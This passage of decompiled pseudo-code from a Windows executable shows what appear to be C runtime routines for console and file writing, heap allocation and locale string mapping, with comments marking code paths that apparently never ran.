    *(int *)((int)var_1B20 + 0x40) = v2;
    v4 = (unsigned __int8)((char)(*(char *)(v2 + v3 + 36) * 2) >> 1);
    if (v4 == 2 || v4 == 1) {
      // never ran
      if ((a3 & 1) != 0) {
        v5 = sub_4017e8();
        *(int *)v5 = 0;
        v6 = sub_40181c();
        *(int *)v6 = 22;
        sub_401a47();
        v7 = -1;
        return v7;
      }
      a1 = *(int *)((int)var_1B20 + 0x54);
    }
    if ((unsigned __int8)(*(_BYTE *)(v2 + v3 + 4) & 0x20) != 0) {
      // never ran
      *(int *)((int)var_1B20 + 0x1c) = 2;
      *(int *)((int)var_1B20 + 0x18) = 0;
      *(__int64 *)((int)var_1B20 + 0x10) = a1;
      sub_407836(v2,*(int *)((int)var_1B20 + 0x10),*(int *)((int)var_1B20 + 0x14), 0, 2);
    }
    v8 = *(int *)((int)var_1B20 + 0x54);
    *(int *)((int)var_1B20 + 0x1c) = v8;
    v9 = sub_404698(v8);
    if (v9 != 0 && *(char *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458) + 4) <= -1) {
      // never ran
      v10 = sub_402ea3();
      v11 = *(int *)(*(int *)(v10 + 108) + 168);
      *(int *)((int)var_1B20 + 0x1c) = (int)var_1B20 + 0x34;
      *(int *)((int)var_1B20 + 0x58) = (unsigned int)(v11 == 0);
      v12 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
      *(int *)((int)var_1B20 + 0x18) = v12;
      v13 = GetConsoleMode(v12,(int)var_1B20 + 0x34);
      if (v13 != 0 && (*(int *)((int)var_1B20 + 0x58) == 0 || v4 != 0)) {
        code_page = GetConsoleCP();
        v15 = *(int *)((int)var_1B20 + 0x4c);
        *(int *)((int)var_1B20 + 0x54) = 0;
        *(int *)((int)var_1B20 + 0x2c) = code_page;
        *(int *)((int)var_1B20 + 0x50) = 0;
        *(int *)((int)var_1B20 + 0x48) = v15;
        *(int *)((int)var_1B20 + 0x5c) = 0;
        *(int *)((int)var_1B20 + 0x30) = 10;
        v16 = 0;
        v17 = 0;
        v18 = 0;
        while (v18 < a3) {
          *(int *)((int)var_1B20 + 0x58) = 0;
          if (v4 != 0) {
            if (v4 == 1 || v4 == 2) {
              v19 = *(_WORD *)v15;
              v16 = v19;
              *(int *)((int)var_1B20 + 0x50) = v16;
              v15 += 2;
              *(int *)((int)var_1B20 + 0x58) = (unsigned int)(v19 == *(_WORD *)((int)var_1B20 + 0x30));
              v18 = *(_DWORD *)((int)var_1B20 + 0x5c) + 2;
              *(int *)((int)var_1B20 + 0x48) = v15;
              *(_DWORD *)((int)var_1B20 + 0x5c) = v18;
            }
            if (v4 != 1 && v4 != 2) {
              continue;
            }
            *(int *)((int)var_1B20 + 0x1c) = v16;
            v20 = sub_408677(v16, v16);
            v16 = *(int *)((int)var_1B20 + 0x50);
            if ((unsigned __int16)v20 != (unsigned __int16)v16) {
              goto LABEL_40694b;
            }
            v21 = (int)v17 + 2;
            if (*(int *)((int)var_1B20 + 0x58) == 0) {
              v17 = v21;
            }
            else {
              *(int *)((int)var_1B20 + 0x1c) = 13;
              *(int *)((int)var_1B20 + 0x50) = 13;
              v22 = sub_408677(v16, 13);
              v16 = *(int *)((int)var_1B20 + 0x50);
              if ((unsigned __int16)v22 != (unsigned __int16)v16) {
                v17 = v21;
                goto LABEL_40694b;
              }
              (*(int *)((int)var_1B20 + 0x60))++;
              v17 += 3;
            }
          }
          else {
            v23 = *(char *)v15;
            v24 = *(int *)((int)var_1B20 + 0x40);
            *(int *)((int)var_1B20 + 0x34) = (unsigned int)(v23 == 10);
            v25 = *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458);
            *(int *)((int)var_1B20 + 0x58) = v25;
            if (*(int *)(v24 + v25 + 56) == 0) {
              *(int *)((int)var_1B20 + 0x1c) = v23;
              v26 = sub_405170((int)v23);
              if (v26 != 0) {
                v27 = *(int *)((int)var_1B20 + 0x48);
                v28 = *(int *)((int)var_1B20 + 0x4c) - v27 + (int)a3;
                if (v28 == 0 || v28 == 1) {
                  v29 = *(int *)((int)var_1B20 + 0x40);
                  v30 = *(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458;
                  *(_BYTE *)(v29 + *(int *)v30 + 52) = *(_BYTE *)v27;
                  *(int *)(v29 + *(int *)v30 + 56) = 1;
                  v17++;
                  error_code = 0;
                  goto LABEL_406a62;
                }
                *(int *)((int)var_1B20 + 0x1c) = 2;
                *(int *)((int)var_1B20 + 0x18) = v27;
                *(int *)((int)var_1B20 + 0x14) = (int)var_1B20 + 0x50;
                v32 = sub_40865f((int)var_1B20 + 0x50, v27, 2);
                if (v32 == -1) {
                  error_code = 0;
                  goto LABEL_406a62;
                }
                (*(int *)((int)var_1B20 + 0x5c))++;
                v33 = *(int *)((int)var_1B20 + 0x48) + 1;
                goto LABEL_406792;
              }
              *(int *)((int)var_1B20 + 0x1c) = 1;
              *(int *)((int)var_1B20 + 0x18) = *(int *)((int)var_1B20 + 0x48);
            }
            else {
              v34 = v24 + v25;
              *(_BYTE *)((int)var_1B20 + 0x1b10) = *(_BYTE *)(v34 + 52);
              *(char *)((int)var_1B20 + 0x1b11) = v23;
              *(int *)((int)var_1B20 + 0x1c) = 2;
              *(int *)(v34 + 56) = 0;
              *(int *)((int)var_1B20 + 0x18) = (int)var_1B20 + 0x1b10;
            }
            *(int *)((int)var_1B20 + 0x14) = (int)var_1B20 + 0x50;
            v35 = sub_40865f((int)var_1B20 + 0x50,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            if (v35 == -1) {
              error_code = 0;
              goto LABEL_406a62;
            }
            v33 = *(int *)((int)var_1B20 + 0x48);
LABEL_406792:
            (*(int *)((int)var_1B20 + 0x5c))++;
            *(int *)((int)var_1B20 + 0x1c) = 0;
            *(int *)((int)var_1B20 + 0x18) = 0;
            *(int *)((int)var_1B20 + 0x14) = 5;
            *(int *)((int)var_1B20 + 0x48) = v33 + 1;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
            *(int *)((int)var_1B20 + 0xc) = 1;
            *(int *)((int)var_1B20 + 8) = (int)var_1B20 + 0x50;
            *(__int64 *)var_1B20 = *(_DWORD *)((int)var_1B20 + 0x2c);
            v36 = WideCharToMultiByte(*(int *)var_1B20,*(int *)((int)var_1B20 + 4),(int)var_1B20 + 0x50, 1,(int)var_1B20 + 0x1b10, 5, 0, 0);
            *(int *)((int)var_1B20 + 0x58) = v36;
            if (v36 == 0) {
              error_code = 0;
              goto LABEL_406a62;
            }
            *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x54);
            *(int *)((int)var_1B20 + 0x14) = v36;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
            v37 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
            *(int *)((int)var_1B20 + 0xc) = v37;
            v38 = WriteFile(v37,(int)var_1B20 + 0x1b10, v36,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            if (v38 == 0) {
              goto LABEL_40694b;
            }
            v39 = *(int *)((int)var_1B20 + 0x60);
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c) + (unsigned int)v39;
            if (*(int *)((int)var_1B20 + 0x54) < *(int *)((int)var_1B20 + 0x58)) {
              error_code = 0;
              goto LABEL_406a68;
            }
            if (*(int *)((int)var_1B20 + 0x34) != 0) {
              *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x54);
              *(int *)((int)var_1B20 + 0x14) = 1;
              *(_BYTE *)((int)var_1B20 + 0x1b10) = 13;
              *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
              v40 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
              *(int *)((int)var_1B20 + 0xc) = v40;
              v41 = WriteFile(v40,(int)var_1B20 + 0x1b10, 1,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
              if (v41 == 0) {
                goto LABEL_40694b;
              }
              if (*(int *)((int)var_1B20 + 0x54) < 1) {
                error_code = 0;
                goto LABEL_406a62;
              }
              (*(int *)((int)var_1B20 + 0x60))++;
              v17++;
            }
            v16 = *(int *)((int)var_1B20 + 0x50);
          }
          v18 = *(int *)((int)var_1B20 + 0x5c);
          v15 = *(int *)((int)var_1B20 + 0x48);
        }
        error_code = 0;
        goto LABEL_406a62;
      }
    }
    v42 = *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458);
    v43 = *(int *)((int)var_1B20 + 0x40);
    if (*(char *)(v43 + v42 + 4) > -1) {
      // never ran
      *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
      *(_DWORD *)((int)var_1B20 + 0x14) = a3;
      v44 = *(int *)((int)var_1B20 + 0x4c);
      *(int *)((int)var_1B20 + 0x10) = v44;
      v45 = *(int *)(v43 + v42);
      *(int *)((int)var_1B20 + 0xc) = v45;
      v46 = WriteFile(v45, v44, a3,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
      if (v46 != 0) {
        v17 = *(int *)((int)var_1B20 + 0x3c);
        error_code = 0;
        goto LABEL_406a62;
      }
      v17 = 0;
    }
    else {
      v47 = *(_DWORD *)((int)var_1B20 + 0x4c);
      *(int *)((int)var_1B20 + 0x50) = 0;
      if (v4 != 0) {
        // never ran
        if (v4 != 2) {
          *(_DWORD *)((int)var_1B20 + 0x54) = v47;
          *(int *)((int)var_1B20 + 0x30) = 10;
          while (true) {
            *(int *)((int)var_1B20 + 0x34) = 0;
            v48 = v47 - *(int *)((int)var_1B20 + 0x4c);
            v49 = *(int *)((int)var_1B20 + 0x54);
            v50 = (int)var_1B20 + 0x64;
            for (v51 = 0; v51 < 1704 && v48 < a3; v51 += 2) {
              v52 = *(_WORD *)v49;
              v49 += 2;
              *(int *)((int)var_1B20 + 0x54) = v49;
              if (v52 == *(_WORD *)((int)var_1B20 + 0x30)) {
                *(int *)((int)var_1B20 + 0x1c) = 13;
                *(_WORD *)v50 = 13;
                v50 += 2;
                v51 += 2;
                v49 = *(int *)((int)var_1B20 + 0x54);
              }
              *(_WORD *)v50 = v52;
              v48 += 2;
              v50 += 2;
            }
            *(int *)((int)var_1B20 + 0x1c) = 0;
            *(int *)((int)var_1B20 + 0x18) = 0;
            *(int *)((int)var_1B20 + 0x14) = 3413;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0xdb8;
            v53 = (v50 - ((int)var_1B20 + 0x64)) / 2;
            *(int *)((int)var_1B20 + 0xc) = v53;
            *(int *)((int)var_1B20 + 8) = (int)var_1B20 + 0x64;
            *(int *)((int)var_1B20 + 4) = 0;
            *(int *)var_1B20 = 65001;
            length = WideCharToMultiByte(65001, 0,(int)var_1B20 + 0x64, v53,(int)var_1B20 + 0xdb8, 3413, 0, 0);
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c);
            error_code = *(int *)((int)var_1B20 + 0x50);
            *(int *)((int)var_1B20 + 0x58) = length;
            if (length == 0) {
              break;
            }
            *(int *)((int)var_1B20 + 0x5c) = 0;
            v55 = 0;
            while (true) {
              v56 = length - v55;
              *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
              *(int *)((int)var_1B20 + 0x14) = v56;
              v57 = (int)var_1B20 + v55 + 3512;
              *(int *)((int)var_1B20 + 0x10) = v57;
              v58 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
              *(int *)((int)var_1B20 + 0xc) = v58;
              v59 = WriteFile(v58, v57, v56,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
              if (v59 == 0) {
                break;
              }
              v55 = *(int *)((int)var_1B20 + 0x5c) + *(int *)((int)var_1B20 + 0x3c);
              length = *(int *)((int)var_1B20 + 0x58);
              *(int *)((int)var_1B20 + 0x5c) = v55;
              if (v55 >= length) {
                goto LABEL_406cc0;
              }
            }
            error_code = GetLastError();
            *(int *)((int)var_1B20 + 0x50) = error_code;
            length = *(int *)((int)var_1B20 + 0x58);
            v55 = *(int *)((int)var_1B20 + 0x5c);
LABEL_406cc0:
            if (v55 < length) {
              goto LABEL_406a62;
            }
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            v17 = v47 - *(_DWORD *)((int)var_1B20 + 0x4c);
            *(_DWORD *)((int)var_1B20 + 0x5c) = v17;
            if (v17 >= a3) {
              goto LABEL_406a62;
            }
          }
        }
        else {
          *(int *)((int)var_1B20 + 0x30) = 10;
          while (true) {
            *(int *)((int)var_1B20 + 0x34) = 0;
            *(int *)((int)var_1B20 + 0x1c) = 13;
            v60 = v47 - *(int *)((int)var_1B20 + 0x4c);
            v61 = (int)var_1B20 + 0x710;
            for (v62 = 0; v62 < 5118 && v60 < a3; v62 += 2) {
              v63 = *(_WORD *)v47;
              if (v63 == *(_WORD *)((int)var_1B20 + 0x30)) {
                *(int *)((int)var_1B20 + 0x60) += 2;
                *(_WORD *)v61 = 13;
                v61 += 2;
                v62 += 2;
              }
              *(_WORD *)v61 = v63;
              v60 += 2;
              v47 += 2;
              v61 += 2;
            }
            *(_DWORD *)((int)var_1B20 + 0x58) = v47;
            v64 = v61 - ((int)var_1B20 + 0x710);
            *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
            *(int *)((int)var_1B20 + 0x14) = v64;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x710;
            v65 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
            *(int *)((int)var_1B20 + 0xc) = v65;
            v66 = WriteFile(v65,(int)var_1B20 + 0x710, v64,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c);
            error_code = *(int *)((int)var_1B20 + 0x50);
            if (v66 == 0) {
              break;
            }
            v67 = *(int *)((int)var_1B20 + 0x3c);
            v17 += (unsigned int)v67;
            *(_DWORD *)((int)var_1B20 + 0x5c) = v17;
            if (v67 < v64) {
              goto LABEL_406a62;
            }
            v47 = *(_DWORD *)((int)var_1B20 + 0x58);
            if (v47 - *(_DWORD *)((int)var_1B20 + 0x4c) >= a3) {
              goto LABEL_406a62;
            }
          }
        }
      }
      else {
        *(_DWORD *)((int)var_1B20 + 0x54) = v47;
        v17 = 0;
        while (true) {
          *(int *)((int)var_1B20 + 0x58) = 0;
          v68 = v47 - *(int *)((int)var_1B20 + 0x4c);
          v69 = (int)var_1B20 + 0x710;
          while (a3 > v68) {
            v70 = *(_BYTE *)v47;
            *(_BYTE *)((int)var_1B20 + 0x3b) = v70;
            *(int *)((int)var_1B20 + 0x54) = v47 + 1;
            v71 = *(int *)((int)var_1B20 + 0x58);
            if (v70 == 10) {
              (*(int *)((int)var_1B20 + 0x60))++;
              *(_BYTE *)v69 = 13;
              v69++;
              v71++;
            }
            *(_BYTE *)v69 = *(_BYTE *)((int)var_1B20 + 0x3b);
            v69++;
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            v72 = (unsigned int)v71 + 1;
            *(_DWORD *)((int)var_1B20 + 0x58) = v72;
            v68++;
            if (v72 >= 0x13ff) {
              goto LABEL_4069fb;
            }
          }
LABEL_4069fb:
          v73 = v69 - ((int)var_1B20 + 0x710);
          *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
          *(int *)((int)var_1B20 + 0x14) = v73;
          *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x710;
          v74 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458));
          *(int *)((int)var_1B20 + 0xc) = v74;
          v75 = WriteFile(v74,(int)var_1B20 + 0x710, v73,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
          if (v75 == 0) {
            break;
          }
          v76 = *(int *)((int)var_1B20 + 0x3c);
          v17 += (unsigned int)v76;
          if (v76 >= v73) {
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            if (v47 - *(_DWORD *)((int)var_1B20 + 0x4c) < a3) {
              continue;
            }
          }
          error_code = *(int *)((int)var_1B20 + 0x50);
          goto LABEL_406a62;
        }
      }
    }
LABEL_40694b:
    error_code = GetLastError();
LABEL_406a62:
    v39 = *(int *)((int)var_1B20 + 0x60);
LABEL_406a68:
    if (v17 != 0) {
      v7 = v17 - v39;
      return v7;
    }
    if (error_code == 0) {
      // never ran
      v77 = *(int *)((int)var_1B20 + 0x4c);
      if ((unsigned __int8)(*(_BYTE *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_413458) + 4) & 0x40) != 0 && *(_BYTE *)v77 == 26) {
        v7 = 0;
        return v7;
      }
      v78 = sub_40181c();
      *(int *)v78 = 28;
      v79 = sub_4017e8();
      *(int *)v79 = 0;
    }
    else {
      // never ran
      *(int *)((int)var_1B20 + 0x1c) = 5;
      if (error_code != 5) {
        *(int *)((int)var_1B20 + 0x1c) = error_code;
        sub_4017fb(error_code);
      }
      else {
        v80 = sub_40181c();
        *(int *)v80 = 9;
        v81 = sub_4017e8();
        *(int *)v81 = 5;
      }
    }
    v7 = -1;
    return v7;
  }
  v82 = sub_4017e8();
  *(int *)v82 = 0;
  v83 = sub_40181c();
  *(int *)v83 = 22;
  sub_401a47();
  return -1;
}


int __cdecl sub_406d7a(unsigned int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;

  if (a1 > 0xffffffe0U) {
    sub_4040e2(a1);
    v1 = sub_40181c();
    *(int *)v1 = 12;
    return 0;
  }
  while (true) {
    v2 = dword_413454;
    if (v2 == 0) {
      // never ran
      sub_40394c();
      sub_4039a9(30);
      sub_4030a6(255);
      v2 = dword_413454;
    }
    if (a1 == 0) {
      // never ran
      v3 = 1;
    }
    else {
      v3 = a1;
    }
    v4 = HeapAlloc(v2, 0, v3);
    if (v4 == 0) {
      // never ran
      if (dword_413c98 != 0) {
        v5 = sub_4040e2(a1);
        if (v5 == 0) {
          break;
        }
        continue;
      }
      v6 = sub_40181c();
      *(int *)v6 = 12;
LABEL_406de8:
      v7 = sub_40181c();
      *(int *)v7 = 12;
    }
    return v4;
  }
  goto LABEL_406de8;
}


int __cdecl sub_40739a(int a1, int a2, unsigned int a3, int a4, int a5, int a6, int a7, unsigned int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[2086];
    int f_826;
    int f_82a;
    int f_82e;
    int f_832;
    int f_836;
    int f_83a;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  unsigned int v8;
  int v9;
  unsigned int v10;
  int v11;
  unsigned int v12;
  int length;
  int v14;
  __int64 v15;
  unsigned int v16;
  unsigned int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  LocalFrame frame;

  if (a5 >= 1) {
    v1 = a5;
    v2 = a4;
    while (v1 != 0) {
      v1--;
      if (*(_BYTE *)v2 == 0) {
        goto LABEL_4073c6;
      }
      v2++;
    }
    v1 = -1;
LABEL_4073c6:
    v3 = a5 - v1;
    v4 = v3 - 1;
    if (v4 < a5) {
      a5 = v3;
    }
    else {
      a5 = v4;
    }
  }
  if (a8 == 0) {
    // never ran
    a8 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_83a = 0;
  *(__int64 *)((int)&frame + 0x832) = (unsigned int)a5;
  frame.f_82e = a4;
  v5 = (a9 != 0) * 8 + 1;
  frame.f_82a = v5;
  frame.f_826 = a8;
  v6 = MultiByteToWideChar(a8, v5, a4, frame.f_832, frame.f_836, 0);
  if (v6 != 0) {
    if ((int)v6 >= 1) {
      frame.f_83a = -32;
      v7 = 0xffffffe0U / v6;
      if (v7 >= 2) {
        v8 = v6 * 2;
        if (v8 + 8 > v8) {
          v9 = (int)v6 * 2;
          v10 = (unsigned int)v9 + 8;
          if (v10 > 1024) {
            frame.f_83a = v10;
            v11 = sub_406d7a(v10);
            if (v11 == 0) {
              v12 = (int)&frame + 0x83e;
              goto LABEL_40746a;
            }
            *(int *)v11 = 56797;
            v12 = (int)&frame + 0x83e;
          }
          else {
            v12 = (unsigned int)&frame + 0x83e - v10 & 0xfffffff0U;
            if (v12 == 0) {
              v11 = v12;
              goto LABEL_40746a;
            }
            *(int *)v12 = 52428;
            v11 = v12;
          }
          v11 += 8;
LABEL_40746a:
          goto LABEL_407474;
        }
      }
    }
    v12 = (int)&frame + 0x83e;
    v11 = 0;
LABEL_407474:
    if (v11 != 0) {
      *(_DWORD *)(v12 - 4) = v6;
      *(int *)(v12 - 8) = v11;
      *(int *)(v12 - 12) = a5;
      *(int *)(v12 - 16) = a4;
      *(int *)(v12 - 20) = 1;
      *(_DWORD *)(v12 - 24) = a8;
      length = MultiByteToWideChar(a8, 1, a4, a5, v11, v6);
      if (length == 0) {
        v14 = 0;
      }
      else {
        *(int *)(v12 - 4) = 0;
        v15 = v6;
        *(__int64 *)(v12 - 12) = v15;
        *(int *)(v12 - 16) = v11;
        *(_DWORD *)(v12 - 20) = a3;
        *(int *)(v12 - 24) = a2;
        v14 = sub_407b23(a2, a3, v11,*(int *)(v12 - 12),*(int *)(v12 - 8), 0);
        if (v14 != 0) {
          if ((a3 & 0x400) == 0) {
            if (v14 >= 1) {
              *(int *)(v12 - 4) = -32;
              if (0xffffffe0U / (unsigned int)v14 >= 2) {
                v16 = (unsigned int)v14 * 2;
                if (v16 + 8 > v16) {
                  v17 = (unsigned int)v14 * 2 + 8;
                  if (v17 > 1024) {
                    // never ran
                    *(_DWORD *)(v12 - 4) = v17;
                    v18 = sub_406d7a(v17);
                    if (v18 == 0) {
                      *(int *)(v12 - 4) = v11;
                      sub_4075e4(v11);
                      return v14;
                    }
                    *(int *)v18 = 56797;
                  }
                  else {
                    v12 = v12 - v17 & 0xfffffff0U;
                    if (v12 == 0) {
                      *(int *)(v12 - 4) = v11;
                      sub_4075e4(v11);
                      return v14;
                    }
                    *(int *)v12 = 52428;
                    v18 = v12;
                  }
                  v19 = v18 + 8;
                  goto LABEL_40753c;
                }
              }
            }
            v19 = 0;
LABEL_40753c:
            if (v19 != 0) {
              *(int *)(v12 - 4) = v14;
              *(int *)(v12 - 8) = v19;
              *(_DWORD *)(v12 - 12) = v6;
              *(int *)(v12 - 16) = v11;
              *(_DWORD *)(v12 - 20) = a3;
              *(int *)(v12 - 24) = a2;
              v20 = sub_407b23(a2, a3, v11, v6, v19, v14);
              if (v20 != 0) {
                *(int *)(v12 - 4) = 0;
                *(int *)(v12 - 8) = 0;
                if (a7 != 0) {
                  *(int *)(v12 - 12) = a7;
                  v21 = (int)v12 - 16;
                  *(int *)v21 = a6;
                }
                else {
                  // never ran
                  *(int *)(v12 - 12) = 0;
                  v21 = (int)v12 - 16;
                  *(int *)v21 = 0;
                }
                *(int *)(v21 - 4) = v14;
                *(int *)(v21 - 8) = v19;
                *(__int64 *)(v21 - 16) = a8;
                v14 = WideCharToMultiByte(*(int *)(v21 - 16),*(int *)(v21 - 12), v19, v14,*(int *)v21,*(int *)(v21 + 4),*(int *)(v21 + 8),*(int *)(v21 + 12));
                v12 = v21 + 16;
              }
              *(int *)(v12 - 4) = v19;
              sub_4075e4(v19);
            }
          }
          else {
            // never ran
            if (a7 != 0 && a7 >= v14) {
              *(int *)(v12 - 4) = a7;
              *(int *)(v12 - 8) = a6;
              *(_DWORD *)(v12 - 12) = v6;
              *(int *)(v12 - 16) = v11;
              *(_DWORD *)(v12 - 20) = a3;
              *(int *)(v12 - 24) = a2;
              sub_407b23(a2, a3, v11, v6, a6, a7);
            }
          }
        }
      }
      *(int *)(v12 - 4) = v11;
      sub_4075e4(v11);
      return v14;
    }
  }
  return 0;
}


int __cdecl sub_40759e(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8, int a9)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_401ccf(&frame, 0, a1);
  v1 = sub_40739a(&frame, a2, a3, a4, a5, a6, a7, a8, a9);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


void __cdecl sub_4075e4(int a1)
{
  int v1;

  if (a1 == 0) {
    return;
  }
  v1 = a1 - 8;
  if (*(int *)v1 != 56797) {
    return;
  }
  sub_404563(v1);
  return;
}


int __cdecl sub_407602(int a1, int a2, int a3, unsigned int a4, int a5, int a6, int a7)
{
  typedef struct {
    unsigned __int8 unknown_0[1039];
    int f_40f;
    int f_413;
    int f_417;
    int f_41b;
    int f_41f;
    int f_423;
  } LocalFrame;
  int v1;
  int v2;
  unsigned int v3;
  int v4;
  unsigned int v5;
  int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;
  LocalFrame frame;

  if (a6 == 0) {
    // never ran
    a6 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_423 = 0;
  *(__int64 *)((int)&frame + 0x41b) = a4;
  frame.f_417 = a3;
  v1 = (a7 != 0) * 8 + 1;
  frame.f_413 = v1;
  frame.f_40f = a6;
  v2 = MultiByteToWideChar(a6, v1, a3, frame.f_41b, frame.f_41f, 0);
  if (v2 != 0) {
    if (v2 >= 1 && (unsigned int)v2 <= 0x7ffffff0) {
      v3 = (unsigned int)v2 * 2;
      if (v3 + 8 > v3) {
        v4 = v2 * 2;
        v5 = (unsigned int)v4 + 8;
        if (v5 > 1024) {
          frame.f_423 = v5;
          v6 = sub_406d7a(v5);
          if (v6 == 0) {
            return 0;
          }
          *(int *)v6 = 56797;
          v7 = (int)&frame + 0x427;
        }
        else {
          v7 = (int)((int)&frame + 0x427 - (int)v5 & 0xfffffff0U);
          if (v7 == 0) {
            return 0;
          }
          *(int *)v7 = 52428;
          v6 = v7;
        }
        v8 = v6 + 8;
        goto LABEL_4076a4;
      }
    }
    v7 = (int)&frame + 0x427;
    v8 = 0;
LABEL_4076a4:
    if (v8 != 0) {
      v9 = v2 * 2;
      *(int *)(v7 - 4) = v9;
      *(__int64 *)(v7 - 12) = v8;
      sub_404120(*(int *)(v7 - 12),(unsigned __int8)*(int *)(v7 - 8), v9);
      *(int *)(v7 - 4) = v2;
      *(_DWORD *)(v7 - 8) = v8;
      *(_DWORD *)(v7 - 12) = a4;
      *(int *)(v7 - 16) = a3;
      *(int *)(v7 - 20) = 1;
      *(int *)(v7 - 24) = a6;
      v10 = MultiByteToWideChar(a6, 1, a3, a4, v8, v2);
      if (v10 == 0) {
        v11 = 0;
      }
      else {
        *(int *)(v7 - 4) = a5;
        *(int *)(v7 - 8) = v10;
        *(_DWORD *)(v7 - 12) = v8;
        *(int *)(v7 - 16) = a2;
        v11 = GetStringTypeW(a2, v8, v10, a5);
      }
      *(_DWORD *)(v7 - 4) = v8;
      sub_4075e4(v8);
      return v11;
    }
  }
  return 0;
}


int __cdecl sub_4076fa(int a1, int a2, int a3, int a4, int a5, int a6, int a7)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_401ccf(&frame, 0, a1);
  v1 = sub_407602(&frame, a2, a3, a4, a5, a6, a7);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_4078a9(int a1)
{
  int v1;
  unsigned int v2;

  dword_413414++;
  v1 = sub_4045e3(4096);
  *(int *)(a1 + 8) = v1;
  if (v1 == 0) {
    // never ran
    *(int *)(a1 + 12) |= 4;
    *(int *)(a1 + 8) = a1 + 20;
    *(int *)(a1 + 24) = 2;
  }
  else {
    *(int *)(a1 + 12) |= 8;
    *(int *)(a1 + 24) = 4096;
  }
  v2 = *(_DWORD *)(a1 + 8);
  *(__int64 *)a1 = v2;
  return v2;
}


int __cdecl sub_407a7a(int a1)
{
  int v1;

  if (a1 != 0) {
    return HeapSize(dword_413454, 0, a1);
  }
  v1 = sub_40181c();
  *(int *)v1 = 22;
  sub_401a47();
  return -1;
}


int __cdecl sub_407b23(int a1, int a2, int a3, int a4, int a5, int a6)
{
  int v1;
  int v2;

  v1 = dword_413ef0 ^ dword_412000;
  if (v1 != 0) {
    return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int, int, int, int))v1)(0, 0, a1, a2, a3, a4, a5, a6, 0, 0, 0);
  }
  v2 = sub_407af9(a1);
  return LCMapStringW(v2, a2, a3, a4, a5, a6);
}


int __cdecl sub_4083c9(int a1)
{
  int v1;
  int v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = ((a1 & 0x1f) << 6) + *(int *)((a1 >> 5) * 4 + (int)&dword_413458);
  if (*(int *)(v1 + 8) == 0) {
    // never ran
    sub_4043e4(10);
    if (*(int *)(v1 + 8) == 0) {
